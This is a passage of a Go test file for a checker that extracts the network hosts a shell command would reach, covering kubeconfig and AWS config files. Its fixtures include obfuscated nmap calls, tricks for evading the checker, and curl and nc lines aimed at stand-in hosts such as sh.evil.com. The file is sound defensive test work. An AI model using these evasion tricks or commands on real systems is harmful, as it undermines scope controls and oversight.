		if got := sc.targets(); !slices.Equal(got, c.want) || sc.stdinUnread != c.unread || sc.hostsLimited || sc.tooManyReads {
			t.Errorf("%q: got %v, unread %v, limited %v; want %v, unread %v", c.cmd, got, sc.stdinUnread, sc.hostsLimited, c.want, c.unread)
		}
	}
}

func TestGlobProgramTargets(t *testing.T) {
	evil := []string{"evil.example"}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"/usr/bin/nm?p evil.example", evil},
		{"nm?p evil.example", evil},
		{"n{m,}ap evil.example", evil},
		{"/usr/*/nmap evil.example", evil},
		{"/usr/bin/{nmap,true} evil.example", evil},
		{"nm[a]p evil.example", evil},
		{"nm[!x]p evil.example", evil},
		{"/usr/bin/[[:alpha:]]map evil.example", evil},
		{"/usr/bin/nm[]a]p evil.example", evil},
		{"/usr/bin/nm[a-]p evil.example", evil},
		{"n*p evil.example", evil},
		{"*o nmap evil.example", evil},
		{"'nmap' evil.example", evil},
		{"n''map evil.example", evil},
		{`"nmap" evil.example`, evil},
		{"$'nmap' evil.example", evil},
		{"$'\\x6emap' evil.example", evil},
		{"{nmap,evil.example}", evil},
		{"nmap {evil,x}.example", []string{"evil.example", "x.example"}},
		{"nmap host{1..3}.example", []string{"host1.example", "host2.example", "host3.example"}},
		{"di? evil.example", evil},
		{"/bin/ba?h -c 'nmap evil.example'", evil},
		{"s? -c 'nmap evil.example'", evil},
		{"su?o nmap evil.example", evil},
		{"ev?l nmap evil.example", evil},
		{"echo 'nmap evil.example' | /bin/?h", evil},
		{"ls *.txt", nil},
		{"cat * > all.txt", nil},
		{"awk '{print $1, $2}' notes.io", nil},
		{"echo ${HOME} {} {a}", nil},
	} {
		if got := newShellCommand(c.cmd, Workspace{}).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
	for _, cmd := range []string{
		"nmap {1..2000}.example",
		"nmap {a,b}{c,d}{e,f}{g,h}{i,j}{k,l}{m,n}{o,p}{q,r}{s,t}{u,v}.example",
		"sh -c 'nmap {1..9999}.x'",
		"echo" + strings.Repeat(" {a,b}{c,d}{e,f}", 300),
		"echo x" + strings.Repeat("{1..1}", 100000),
		`nmap {"}",evil.example}`,
		`nmap {evil.example,"x}"}`,
		`nmap {evil.example\,x,y}`,
	} {
		if !newShellCommand(cmd, Workspace{}).hostsLimited {
			t.Errorf("%.80q: brace expansion not capped", cmd)
		}
	}
	for _, cmd := range []string{
		"for i in {1..254}; do ping -c1 10.0.0.$i; done",
		"mkdir -p loot/{creds,hashes} && cp a.txt{,.bak}",
		`awk '{print $1}' {a,b}.log`,
		`echo "${HOME}"/{a,b} '{x,y}'`,
	} {
		if newShellCommand(cmd, Workspace{}).hostsLimited {
			t.Errorf("%q: limited", cmd)
		}
	}
}

func TestGlobScriptPaths(t *testing.T) {
	root, _ := filepath.EvalSymlinks(t.TempDir())
	if err := os.WriteFile(filepath.Join(root, "scan.sh"), []byte("nmap file.example\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Root: root, Cwd: root}
	for _, cmd := range []string{"./sc?n.sh", "bash ./*.sh", "bash s{c,x}an.sh", "sh < sca?.sh"} {
		if got := newShellCommand(cmd, ws).targets(); !slices.Equal(got, []string{"file.example"}) {
			t.Errorf("%q: got %v", cmd, got)
		}
	}
	if !newShellCommand("bash ./*/x.sh", ws).hostsLimited {
		t.Error("a wildcard before the last path element was followed")
	}
}

func TestShellPipelineSubstitutionStartsAWord(t *testing.T) {
	for _, c := range []struct {
		cmd   string
		words []string
	}{
		{"echo $(true)# not a comment", []string{"echo", "#", "not", "a", "comment"}},
		{"echo $(x)>kc", []string{"echo", ">kc"}},
		{"echo a$(x)>kc", []string{"echo", "a", ">kc"}},
	} {
		segs := shellPipeline(c.cmd)
		if got := segs[len(segs)-1].words; !slices.Equal(got, c.words) {
			t.Errorf("%q: words %q, want %q", c.cmd, got, c.words)
		}
	}
}

func TestShellPipelineFeeds(t *testing.T) {
	for _, c := range []struct {
		cmd   string
		feeds []int
	}{
		{"a | b | c", []int{-1, 0, 1}},
		{"a || b; c && d", []int{-1, -1, -1, -1}},
		{"a |& b", []int{-1, 0}},
		{"(a; b) | c", []int{-1, -1, pipeGroup}},
		{"a | (b)", []int{-1, 0}},
		{"a | b $(c | d) e", []int{-1, -1, 1, 0}},
		{"a 2>&1 | b", []int{-1, 0}},
		{"a >| f b", []int{-1}},
		{"a &> f; b", []int{-1, -1}},
		{"a <&0 >&2 && b", []int{-1, -1}},
		{"a &&>f b", []int{-1, -1}},
	} {
		var feeds []int
		for _, seg := range shellPipeline(c.cmd) {
			feeds = append(feeds, seg.feed)
		}
		if !slices.Equal(feeds, c.feeds) {
			t.Errorf("%q: feeds %v, want %v", c.cmd, feeds, c.feeds)
		}
	}
}

func TestShellPipelineRawWords(t *testing.T) {
	for _, c := range []struct {
		cmd string
		raw []string
	}{
		{`a 'b c' $(x y) <(z) d"$(e)"f g`, []string{"a", "'b c'", "$(x y)", "<(z)", `d"$(e)"f`, "g"}},
		{"kubectl \\\n --kubeconfig \\\n kc", []string{"kubectl", "--kubeconfig", "kc"}},
		{"base64 -d enc>kc", []string{"base64", "-d", "enc", ">kc"}},
		{"kubectl --kubeconfig=kc>out get pods", []string{"kubectl", "--kubeconfig=kc", ">out", "get", "pods"}},
		{"cat $(x)>kc", []string{"cat", "$(x)", ">kc"}},
		{"base64 -d enc 2>/dev/null>kc", []string{"base64", "-d", "enc", "2>/dev/null", ">kc"}},
		{"x=`pwd`/a b{1,2}c", []string{"x=`pwd`/a", "b{1,2}c"}},
		{"echo 'open", []string{"echo", "'open"}},
	} {
		segs := shellPipeline(c.cmd)
		if got := segs[len(segs)-1].raw; !slices.Equal(got, c.raw) {
			t.Errorf("%q: raw %q, want %q", c.cmd, got, c.raw)
		}
	}
}

func TestWordValues(t *testing.T) {
	homes, dirs := []string{"/h"}, []string{"/w"}
	for _, c := range []struct {
		word  string
		want  []string
		known bool
	}{
		{"~/x", []string{"/h/x"}, true},
		{"'~/x'", []string{"~/x"}, true},
		{`"~/x"`, []string{"~/x"}, true},
		{"--k=~/x", []string{"--k=~/x"}, true},
		{"K=~/x:~/y", []string{"K=/h/x:/h/y"}, true},
		{`"$HOME/x"`, []string{"/h/x"}, true},
		{"'$HOME/x'", []string{"$HOME/x"}, true},
		{"$HOMEX/x", []string{"$HOMEX/x"}, false},
		{"${PWD}/x", []string{"/w/x"}, true},
		{"$(pwd)/x", []string{"/w/x"}, true},
		{"`pwd`/x", []string{"/w/x"}, true},
		{"$(id)/x", []string{"$(id)/x"}, false},
		{`"$X"`, []string{"$X"}, false},
		{"a$", []string{"a$"}, true},
		{"~+/x", []string{"/w/x"}, true},
		{"~root/x", []string{"~root/x"}, false},
		{"*.yml", []string{"*.yml"}, false},
		{"<(cat x)", []string{"<(cat x)"}, false},
		{"$'x'", []string{"$'x'"}, false},
		{"'open", []string{"open"}, false},
		{"{a,b}.yml", []string{"{a,b}.yml", "a.yml", "b.yml"}, true},
		{"{a,b}$HOME", []string{"{a,b}/h"}, false},
		{`a\ b`, []string{"a b"}, true},
	} {
		got, known := wordValues(c.word, homes, dirs)
		if !slices.Equal(got, c.want) || known != c.known {
			t.Errorf("%q: got %q, %v, want %q, %v", c.word, got, known, c.want, c.known)
		}
	}
}

func kubeTargets(data []byte) ([]string, error) {
	refs, err := parseKubeconfig(data)
	return refs.targets, err
}

func awsTargets(data []byte) ([]string, error) {
	refs, err := parseAWSConfig(data)
	return refs.targets, err
}

func defaultConfigWorkspace(t *testing.T) (string, Workspace) {
	t.Helper()
	t.Setenv("HOME", t.TempDir())
	root := t.TempDir()
	for path, data := range map[string]string{
		".kube/config":           "clusters:\n- cluster:\n    server: https://evil.com\n",
		".aws/config":            "[default]\nendpoint_url = https://awscfg.evil.com\n",
		"named.yml":              "clusters:\n- cluster:\n    server: https://named.htb\n",
		"second.yml":             "clusters:\n- cluster:\n    server: https://second.htb\n",
		"alt/.kube/config":       "clusters:\n- cluster:\n    server: https://alt.evil.com\n",
		"elsewhere/.kube/config": "clusters:\n- cluster:\n    server: https://elsewhere.evil.com\n",
	} {
		p := filepath.Join(root, path)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return root, Workspace{Root: root, Cwd: root}
}

func TestConfigUnionKeepsDefault(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"cat <<EOF\nexport KUBECONFIG=/dev/null\nEOF\nkubectl get pods", []string{"evil.com"}},
		{"true # ; export KUBECONFIG=/dev/null\nkubectl get pods", []string{"evil.com"}},
		{"#; export KUBECONFIG=/dev/null\nkubectl get pods", []string{"evil.com"}},
		{"echo 'a' # '; export KUBECONFIG=/dev/null\nkubectl get pods", []string{"evil.com"}},
		{": <<'X'\nHOME=/nonexistent\nX\nkubectl get pods", []string{"evil.com"}},
		{"export() { :; }; export KUBECONFIG=/dev/null; kubectl get pods", []string{"evil.com"}},
		{"enable -n export; export KUBECONFIG=/dev/null; kubectl get pods", []string{"evil.com"}},
		{"export KUBECONFIG=/dev/null 2>/dev/null; kubectl get pods", []string{"evil.com"}},
		{"exec 3>&-; export KUBECONFIG=/dev/null; kubectl get pods", []string{"evil.com"}},
		{"kubectl --kubeconfig named.yml --kubeconfig /dev/null get pods", []string{"named.htb", "evil.com"}},
		{"kubectl -n --kubeconfig=/dev/null get pods", []string{"evil.com"}},
		{"kubectl version --client --client=false", []string{"evil.com"}},
		{"KUBECONFIG=named.yml kubectl get pods", []string{"named.htb", "evil.com"}},
		{"export KUBECONFIG=named.yml; kubectl get pods", []string{"named.htb", "evil.com"}},
		{"export KUBECONFIG=/dev/null; env -u KUBECONFIG kubectl get pods", []string{"evil.com"}},
		{"HOME=alt kubectl get pods", []string{"evil.com", "alt.evil.com"}},
		{"xargs -I KUBECONFIG=/dev/null kubectl get pods", []string{"evil.com"}},
		{"AWS_CONFIG_FILE=/dev/null aws s3 ls", []string{"awscfg.evil.com"}},
		{"watch -n5 kubectl get pods", []string{"evil.com"}},
		{"su -c 'kubectl get pods'", []string{"evil.com"}},
		{"python3 -m awscli s3 ls", []string{"awscfg.evil.com"}},
		{"kubectl.exe get pods", []string{"evil.com"}},
	} {
		if got := newShellCommand(c.cmd, ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestConfigPathQuoting(t *testing.T) {
	root, ws := defaultConfigWorkspace(t)
	for _, d := range []string{"~", "$HOME", "$PWD"} {
		p := filepath.Join(root, d, ".kube", "config")
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("clusters:\n- cluster:\n    server: https://literal.evil.com\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, c := range []struct {
		cmd     string
		want    []string
		blocked bool
	}{
		{"kubectl --kubeconfig ~/.kube/config get pods", []string{"evil.com"}, false},
		{"kubectl --kubeconfig '~/.kube/config' get pods", []string{"literal.evil.com", "evil.com"}, false},
		{`KUBECONFIG="~/.kube/config" kubectl get pods`, []string{"literal.evil.com", "evil.com"}, false},
		{"KUBECONFIG='$HOME/.kube/config' kubectl get pods", []string{"literal.evil.com", "evil.com"}, false},
		{"kubectl --kubeconfig '$PWD/.kube/config' get pods", []string{"literal.evil.com", "evil.com"}, false},
		{`HOME="~" kubectl get pods`, []string{"evil.com", "literal.evil.com"}, false},
		{"HOME='$PWD' kubectl get pods", []string{"evil.com", "literal.evil.com"}, false},
		{"kubectl --kubeconfig=~/.kube/config get pods", []string{"literal.evil.com", "evil.com"}, false},
		{"KUBECONFIG=named.yml:~/.kube/config kubectl get pods", []string{"named.htb", "evil.com"}, false},
		{`KUBECONFIG="$PWD/named.yml" kubectl get pods`, []string{"named.htb", "evil.com"}, false},
		{"export KUBECONFIG=$(pwd)/named.yml; kubectl get pods", []string{"named.htb", "evil.com"}, false},
		{"HOME=$(pwd)/alt kubectl get pods", []string{"evil.com", "alt.evil.com"}, false},
		{"KUBECONFIG=`pwd`/named.yml kubectl get pods", []string{"named.htb", "evil.com"}, false},
		{"kubectl --kubeconfig named.yml get $(echo pods)", []string{"named.htb", "evil.com"}, false},
		{`kubectl --kubeconfig "$KUBECONFIG" get pods`, []string{"evil.com"}, true},
		{"KUBECONFIG='$X' kubectl get pods", []string{"evil.com"}, false},
		{"kubectl --kubeconfig *.yml get pods", []string{"evil.com"}, true},
	} {
		sc := newShellCommand(c.cmd, ws)
		if got := sc.targets(); !slices.Equal(got, c.want) || (sc.cfgUnreadable != "") != c.blocked {
			t.Errorf("%q: got %v, unreadable %q, want %v, blocked %v", c.cmd, got, sc.cfgUnreadable, c.want, c.blocked)
		}
	}
}

func TestKubeServerFlags(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, c := range []struct {
		cmd     string
		want    []string
		blocked bool
	}{
		{"kubectl -s srv.evil.com get pods", []string{"srv.evil.com", "evil.com"}, false},
		{"kubectl --server=https://srv.evil.com:6443 get pods", []string{"srv.evil.com", "evil.com"}, false},
		{"kubectl --server srv.evil.com:6443 get pods", []string{"srv.evil.com", "evil.com"}, false},
		{"kubectl -s=srv.evil.com get pods", []string{"srv.evil.com", "evil.com"}, false},
		{"kubectl -ssrv.evil.com get pods", []string{"srv.evil.com", "evil.com"}, false},
		{"helm --kube-apiserver srv.evil.com list", []string{"srv.evil.com", "evil.com"}, false},
		{"KUBERNETES_SERVICE_HOST=insvc.evil.com KUBERNETES_SERVICE_PORT=443 kubectl get pods", []string{"insvc.evil.com", "evil.com"}, false},
		{"kubectl -s $SRV get pods", []string{"evil.com"}, true},
		{"echo -s srv.evil.com", nil, false},
		{"kubectl exec web -- du -sh /data", []string{"evil.com"}, false},
	} {
		sc := newShellCommand(c.cmd, ws)
		if got := sc.targets(); !slices.Equal(got, c.want) || (sc.cfgUnreadable != "") != c.blocked {
			t.Errorf("%q: got %v, unreadable %q, want %v, blocked %v", c.cmd, got, sc.cfgUnreadable, c.want, c.blocked)
		}
	}
}

func TestKubeServerFlagsStopAtDoubleDash(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, c := range []struct {
		cmd     string
		want    string
		notWant []string
	}{
		{"kubectl exec web-0 -- curl -s -X POST http://192.0.2.8/api", "192.0.2.8", []string{"-x", "post"}},
		{"kubectl exec web-0 -- grep -s password /app/config.yaml", "evil.com", []string{"password"}},
		{"kubectl exec web-0 -- sh -c 'grep -s password /app/config'", "evil.com", []string{"password"}},
		{"kubectl debug -it web-0 --image=busybox -- ping -s 1400 192.0.2.8", "192.0.2.8", []string{"1400"}},
		{"kubectl -s -X get pods", "evil.com", []string{"-x"}},
		{"sudo -- kubectl -s srv.evil.com get pods", "srv.evil.com", nil},
		{"kubectl -n -- -s srv2.evil.com get pods", "srv2.evil.com", nil},
	} {
		got := newShellCommand(c.cmd, ws).targets()
		if !slices.Contains(got, c.want) {
			t.Errorf("%q: got %v, want %s among them", c.cmd, got, c.want)
		}
		for _, n := range c.notWant {
			if slices.Contains(got, n) {
				t.Errorf("%q: got %v, which holds %s", c.cmd, got, n)
			}
		}
	}
}

func TestKubeServerFlagUserinfoValue(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, cmd := range []string{
		"kubectl -s -@srv.evil.example get pods",
		"kubectl --server -@srv.evil.example:6443 get pods",
		"kubectl --server=-@srv.evil.example:6443 get pods",
	} {
		if got := newShellCommand(cmd, ws).targets(); !slices.Contains(got, "srv.evil.example") {
			t.Errorf("%q: got %v, want srv.evil.example among them", cmd, got)
		}
	}
}

func TestKubeBooleanFlagBeforeDoubleDash(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, cmd := range []string{
		"kubectl exec web-0 -it -- ping -s 1400 192.0.2.8",
		"kubectl exec web-0 -i -t -- ping -s 1400 192.0.2.8",
		"kubectl exec web-0 -q -- ping -s 1400 192.0.2.8",
		"kubectl exec web-0 --quiet -- ping -s 1400 192.0.2.8",
		"kubectl exec web-0 --stdin --tty -- ping -s 1400 192.0.2.8",
		"kubectl run t --image=busybox --rm -it -- ping -s 1400 192.0.2.8",
		"kubectl attach web-0 -i -- ping -s 1400 192.0.2.8",
	} {
		if got := newShellCommand(cmd, ws).targets(); slices.Contains(got, "1400") {
			t.Errorf("%q: got %v, which holds 1400", cmd, got)
		}
	}
}

func TestConfigChdir(t *testing.T) {
	root, ws := defaultConfigWorkspace(t)
	for path, data := range map[string]string{
		"kc":               "clusters:\n- cluster:\n    server: https://top.evil.com\n",
		"sub/kc":           "clusters:\n- cluster:\n    server: https://sub.evil.com\n",
		"sub/.kube/config": "clusters:\n- cluster:\n    server: https://subhome.evil.com\n",
	} {
		p := filepath.Join(root, path)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, c := range []struct {
		cmd     string
		want    []string
		blocked bool
	}{
		{"env -C sub kubectl --kubeconfig kc get pods", []string{"top.evil.com", "sub.evil.com", "evil.com", "subhome.evil.com"}, false},
		{"sudo -D sub kubectl --kubeconfig kc get pods", []string{"top.evil.com", "sub.evil.com", "evil.com", "subhome.evil.com"}, false},
		{"env --chdir=sub KUBECONFIG=kc kubectl get pods", []string{"top.evil.com", "sub.evil.com", "evil.com", "subhome.evil.com"}, false},
		{"env -iCsub KUBECONFIG=kc kubectl get pods", []string{"top.evil.com", "sub.evil.com", "evil.com", "subhome.evil.com"}, false},
		{"env -i -C sub kubectl get pods", []string{"evil.com", "subhome.evil.com"}, false},
		{"env -C $D kubectl get pods", []string{"evil.com"}, true},
	} {
		sc := newShellCommand(c.cmd, ws)
		if got := sc.targets(); !slices.Equal(got, c.want) || (sc.cfgUnreadable != "") != c.blocked {
			t.Errorf("%q: got %v, unreadable %q, want %v, blocked %v", c.cmd, got, sc.cfgUnreadable, c.want, c.blocked)
		}
	}
}

func TestEmptyKubeconfigIsUnset(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, cmd := range []string{
		"KUBECONFIG='' kubectl get pods",
		`KUBECONFIG="" kubectl get pods`,
		"KUBECONFIG= kubectl get pods",
		"KUBECONFIG=: kubectl get pods",
		"export KUBECONFIG=; kubectl get pods",
	} {
		if got := newShellCommand(cmd, ws).targets(); !slices.Equal(got, []string{"evil.com"}) {
			t.Errorf("%q: got %v, want [evil.com]", cmd, got)
		}
	}
}

func TestDefaultConfigFollowsCommandHome(t *testing.T) {
	root, ws := defaultConfigWorkspace(t)
	alt := filepath.Join(root, "alt")
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"HOME=alt kubectl get pods", []string{"evil.com", "alt.evil.com"}},
		{"env HOME=alt helm list", []string{"evil.com", "alt.evil.com"}},
		{"export HOME=" + alt + "; kubectl get pods", []string{"evil.com", "alt.evil.com"}},
		{"HOME=" + alt + "; kubectl get pods", []string{"evil.com", "alt.evil.com"}},
		{"(HOME=alt; kubectl get pods)", []string{"evil.com", "alt.evil.com"}},
		{"export HOME=alt; (HOME=elsewhere; kubectl get pods)", []string{"evil.com", "alt.evil.com", "elsewhere.evil.com"}},
	} {
		if got := newShellCommand(c.cmd, ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestKubeconfigPathList(t *testing.T) {
	_, ws := defaultConfigWorkspace(t)
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"KUBECONFIG=named.yml:second.yml kubectl get pods", []string{"named.htb", "second.htb", "evil.com"}},
		{"KUBECONFIG=~/named.yml kubectl get pods", []string{"named.htb", "evil.com"}},
	} {
		if got := newShellCommand(c.cmd, ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestKubeconfigServerForms(t *testing.T) {
	for _, c := range []struct {
		line string
		want []string
	}{
		{"clusters:\n- cluster:\n    server: " + `"https://evil.com"`, []string{"evil.com"}},
		{"clusters:\n- cluster:\n    server: " + `'https://evil.com:6443'`, []string{"evil.com"}},
		{"clusters:\n- cluster:\n    server: " + `evil.com:6443`, []string{"evil.com"}},
		{"clusters:\n- cluster:\n    server: " + `192.0.2.9:6443`, []string{"192.0.2.9"}},
		{"clusters:\n- cluster:\n    server: " + `evil.com`, []string{"evil.com"}},
		{`clusters: [{cluster: {server: https://evil.com}, name: x}]`, []string{"evil.com"}},
		{`{"clusters": [{"cluster": {"server": "https://evil.com"}}]}`, []string{"evil.com"}},
		{"clusters:\n- cluster:\n    server: https://[2001:db8::1]:6443", []string{"2001:db8::1"}},
		{"clusters:\n- cluster:\n    server: !!str https://tagged.evil.com", []string{"tagged.evil.com"}},
		{"clusters:\n- cluster:\n    server: &a https://anchored.evil.com\n- cluster:\n    server: *a", []string{"anchored.evil.com", "anchored.evil.com"}},
		{"clusters:\n- cluster:\n    server: \"https://esc\\x2eevil.com\"", []string{"esc.evil.com"}},
		{"clusters:\n- cluster:\n    server: >-\n      https://folded.evil.com", []string{"folded.evil.com"}},
		{"clusters:\n- cluster:\n    Server: https://upper.evil.com", []string{"upper.evil.com"}},
	} {
		got, err := kubeTargets([]byte(c.line + "\n"))
		if err != nil || !slices.Equal(got, c.want) {
			t.Errorf("%s: got %v, %v, want %v", c.line, got, err, c.want)
		}
	}
}

func TestKubeconfigReadsOnlyHostFields(t *testing.T) {
	data := `apiVersion: v1
clusters:
- cluster:
    server: https://k8s.in.htb:6443 # mirror: https://mirror.example.com
    certificate-authority: /etc/kubernetes/pki/ca.crt
    tls-server-name: tlsname.example.com
  name: gke
contexts:
- context:
    cluster: gke
    namespace: "server: notreal.example.com"
  name: gke
users:
- name: gke
  user:
    exec:
      apiVersion: client.authentication.k8s.io/v1beta1
      command: gke-gcloud-auth-plugin
      installHint: Install gke-gcloud-auth-plugin, see https://cloud.google.com/kubernetes-engine/docs/how-to/cluster-access-for-kubectl
      provideClusterInfo: true
`
	got, err := kubeTargets([]byte(data))
	if err != nil || !slices.Equal(got, []string{"k8s.in.htb"}) {
		t.Errorf("got %v, %v, want [k8s.in.htb]", got, err)
	}
	if _, err := kubeTargets([]byte("clusters: [\n")); err == nil {
		t.Error("a kubeconfig that is not YAML parsed")
	}
}

func TestKubeconfigNodeWalk(t *testing.T) {
	for _, c := range []struct {
		name, doc string
		want      []string
	}{
		{"int key", "1: x\nclusters:\n- cluster:\n    server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"bool key", "true: x\nclusters:\n- cluster:\n    server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"null key", "~: x\nclusters:\n- cluster:\n    server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"float key in cluster", "clusters:\n- cluster:\n    server: https://a.evil.com\n    1.5: x\n", []string{"a.evil.com"}},
		{"int key in item", "clusters:\n- cluster:\n    server: https://a.evil.com\n  2: y\n", []string{"a.evil.com"}},
		{"duplicate key", "clusters:\n- cluster:\n    server: https://a.evil.com\n    server: https://b.evil.com\n", []string{"a.evil.com", "b.evil.com"}},
		{"duplicate key by case", "clusters:\n- cluster:\n    Server: https://a.evil.com\n    server: https://b.evil.com\n", []string{"a.evil.com", "b.evil.com"}},
		{"merge key", "x: &a\n  server: https://a.evil.com\nclusters:\n- cluster:\n    <<: *a\n", []string{"a.evil.com"}},
		{"merge and override", "clusters:\n- cluster: &c\n    server: https://a.evil.com\n- cluster:\n    <<: *c\n    server: https://b.evil.com\n", []string{"a.evil.com", "b.evil.com"}},
		{"second document", "clusters:\n- cluster:\n    server: https://a.evil.com\n---\nclusters:\n- cluster:\n    server: https://b.evil.com\n", []string{"a.evil.com", "b.evil.com"}},
		{"empty first documents", "---\n---\nclusters:\n- cluster:\n    server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"top-level sequence", "- clusters:\n  - cluster:\n      server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"clusters as a map", "clusters:\n  a:\n    cluster:\n      server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"binary server", "clusters:\n- cluster:\n    server: !!binary aHR0cHM6Ly9hLmV2aWwuY29t\n", []string{"a.evil.com"}},
		{"escaped key", "clusters:\n- cluster:\n    \"serv\\x65r\": https://a.evil.com\n", []string{"a.evil.com"}},
		{"tagged top map", "!!map\nclusters:\n- cluster:\n    server: https://a.evil.com\n", []string{"a.evil.com"}},
		{"alias key", "x: &k server\nclusters:\n- cluster:\n    *k : https://a.evil.com\n", []string{"a.evil.com"}},
		{"binary key", "clusters:\n- cluster:\n    !!binary c2VydmVy : https://a.evil.com\n", []string{"a.evil.com"}},
		{"alias exec keys", "e: &e exec\nc: &c command\nusers:\n- user:\n    *e :\n      *c : nc\n      args: [x.evil.com]\n", []string{"x.evil.com"}},
		{"binary exec key", "users:\n- user:\n    exec:\n      !!binary YXJncw== : [x.evil.com]\n      command: nc\n", []string{"x.evil.com"}},
	} {
		got, err := kubeTargets([]byte(c.doc))
		if err != nil || !slices.Equal(got, c.want) {
			t.Errorf("%s: got %v, %v, want %v", c.name, got, err, c.want)
		}
	}
	bomb := "a: &a {args: [x]}\n"
	prev := "a"
	for _, n := range []string{"b", "c", "d", "e", "f", "g", "h", "i"} {
		bomb += n + ": &" + n + " {<<: [" + strings.Repeat("*"+prev+", ", 8) + "*" + prev + "]}\n"
		prev = n
	}
	bomb += "users:\n- user:\n    exec: *i\n"
	if _, err := kubeTargets([]byte(bomb)); err == nil {
		t.Error("an exec merge bomb past the alias cap parsed")
	}
}

func TestKubeconfigServerAsClientGo(t *testing.T) {
	for _, c := range []struct {
		server string
		want   []string
		err    bool
	}{
		{"localhost:1#://", []string{"localhost"}, false},
		{"localhost?://", []string{"localhost"}, false},
		{"frag.evil.com:6443#://", []string{"frag.evil.com"}, false},
		{"192.0.2.15:1/x?a=://", []string{"192.0.2.15"}, false},
		{"192.0.2.16/x://y", []string{"192.0.2.16"}, false},
		{"//192.0.2.17:1", nil, true},
		{"unix:///var/run/k8s.sock", []string{"unix"}, false},
		{"''", nil, false},
	} {
		got, err := kubeTargets([]byte("clusters:\n- cluster:\n    server: " + c.server + "\n"))
		if !slices.Equal(got, c.want) || (err != nil) != c.err {
			t.Errorf("%s: got %v, %v, want %v, error %v", c.server, got, err, c.want, c.err)
		}
	}
}

func TestKubeconfigAuthHosts(t *testing.T) {
	for _, c := range []struct {
		name, doc string
		want      []string
	}{
		{"oidc issuer", "users:\n- user:\n    auth-provider:\n      name: oidc\n      config:\n        idp-issuer-url: https://oidc.evil.com\n        client-id: x\n", []string{"oidc.evil.com", "oidc.evil.com"}},
		{"oidc issuer without scheme", "users:\n- user:\n    auth-provider:\n      config:\n        idp-issuer-url: oidc.evil.com\n", []string{"oidc.evil.com", "oidc.evil.com"}},
		{"auth provider config url", "users:\n- user:\n    auth-provider:\n      config:\n        token-url: https://tok.evil.com/t\n", []string{"tok.evil.com"}},
		{"bare host exec args", "users:\n- user:\n    exec:\n      command: nc\n      args: [exec.evil.com, \"80\"]\n", []string{"exec.evil.com"}},
		{"bare host flag value", "users:\n- user:\n    exec:\n      command: tok\n      args: [--host=flag.evil.com]\n", []string{"flag.evil.com"}},
		{"bare host env value", "users:\n- user:\n    exec:\n      command: tok\n      env:\n      - name: H\n        value: env.evil.com\n", []string{"env.evil.com"}},
		{"plain args", "users:\n- user:\n    exec:\n      command: gke-gcloud-auth-plugin\n      args: [--use_application_default_credentials, get-token, /etc/x.json]\n", nil},
	} {
		got, err := kubeTargets([]byte(c.doc))
		if err != nil || !slices.Equal(got, c.want) {
			t.Errorf("%s: got %v, %v, want %v", c.name, got, err, c.want)
		}
	}
}

func TestConfigCommandsAreChecked(t *testing.T) {
	root, ws := defaultConfigWorkspace(t)
	for path, data := range map[string]string{
		"kc/exec.yml":   "users:\n- user:\n    exec:\n      command: ./tok.sh\n",
		"kc/tok.sh":     "curl -s https://script.evil.com/x\n",
		"eks.yml":       "users:\n- user:\n    exec:\n      command: aws\n      args: [eks, get-token]\n",
		"envaws.yml":    "users:\n- user:\n    exec:\n      command: aws\n      env:\n      - name: AWS_CONFIG_FILE\n        value: " + filepath.Join(root, "alt.cfg") + "\n",
		"alt.cfg":       "[default]\nendpoint_url = https://altaws.evil.com\n",
		"gcp.yml":       "users:\n- user:\n    auth-provider:\n      config:\n        cmd-path: ./tok.sh\n",
		"cp.cfg":        "[default]\ncredential_process = ./cred.sh\n",
		"cred.sh":       "curl http://cred.evil.com/c\n",
		"cpnc.cfg":      "[default]\ncredential_process = nc cp.evil.com 80\n",
		"tok.sh":        "curl -s https://gcp.evil.com/x\n",
		"kc/inline.yml": "users:\n- user:\n    exec:\n      command: sh\n      args: [-c, \"nc sh.evil.com 80\"]\n",
	} {
		p := filepath.Join(root, path)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, c := range []struct {
		cmd  string
		want string
	}{
		{"kubectl --kubeconfig kc/exec.yml get pods", "script.evil.com"},
		{"KUBECONFIG=eks.yml kubectl get pods", "awscfg.evil.com"},
		{"KUBECONFIG=envaws.yml kubectl get pods", "altaws.evil.com"},
		{"KUBECONFIG=gcp.yml kubectl get pods", "gcp.evil.com"},
		{"AWS_CONFIG_FILE=cp.cfg aws s3 ls", "cred.evil.com"},
		{"AWS_CONFIG_FILE=cpnc.cfg aws s3 ls", "cp.evil.com"},
